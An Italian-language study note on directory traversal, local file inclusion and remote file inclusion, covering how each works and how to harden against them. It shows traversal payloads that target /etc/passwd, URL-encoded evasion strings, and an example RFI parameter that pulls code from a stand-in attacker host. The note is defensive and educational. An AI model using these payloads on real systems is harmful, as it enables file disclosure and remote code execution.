---
tags: [theory, cybersec, web-appsec]
aliases: [Directory Traversal, Path Traversal, LFI, RFI, Local File Inclusion, Remote File Inclusion]
standards: [OWASP]
ports_protocols: [HTTP/80, HTTPS/443]
date: 2026-12-13
---

# 🧠 Directory Traversal, LFI e RFI

## 📖 Definizione e Principio di Funzionamento

Queste vulnerabilità derivano dall'uso di input utente non sanificati per costruire percorsi di file o includere risorse nel codice lato server.

## ⚔️ Vettori di Attacco e Varianti

### Variante 1: Directory Traversal (Path Traversal)
* **Dinamica:** Uso di sequenze punto-punto-barra (`../` su Linux/macOS, `..\` su Windows) o percorsi assoluti per uscire dal *web root* e leggere file di sistema (es. `/etc/passwd`).
* **Evasione tramite URL Encoding:** `%2e%2e%2f`, `%2e%2e/`, `..%2f`, `%2e%2e%5c`.

### Variante 2: Local File Inclusion (LFI)
* **Dinamica:** L'applicazione include ed esegue file locali specificati dall'utente. Consente la lettura di file riservati (`/etc/passwd`) e, in certe condizioni (es. *log poisoning*), l'esecuzione di codice arbitrario.

### Variante 3: Remote File Inclusion (RFI)
* **Dinamica:** L'applicazione accetta percorsi di rete esterni (es. `?page=http://malicious.example.org/malware.html`), scaricando ed eseguendo codice ospitato sul server dell'attaccante, portando direttamente a **Remote Code Execution (RCE)**.

## 🛡️ Hardening, Mitigazione e Rilevamento

- **Prevenzione / Hardening:** Non memorizzare file sensibili nel web root; evitare input utente diretti nelle chiamate al filesystem; circoscrivere i percorsi e applicare validazione basata su **allowlisting**; disabilitare l'inclusione di file remoti nella configurazione del linguaggio/server.

## 🔗 Collegamenti

- **Strumenti e Comandi:** [[gobuster]] · [[ffuf]] · [[feroxbuster]] · [[burp-suite]]
- **Concetti correlati:** [[command-e-ldap-injection]]
- **Playbook:** N/D
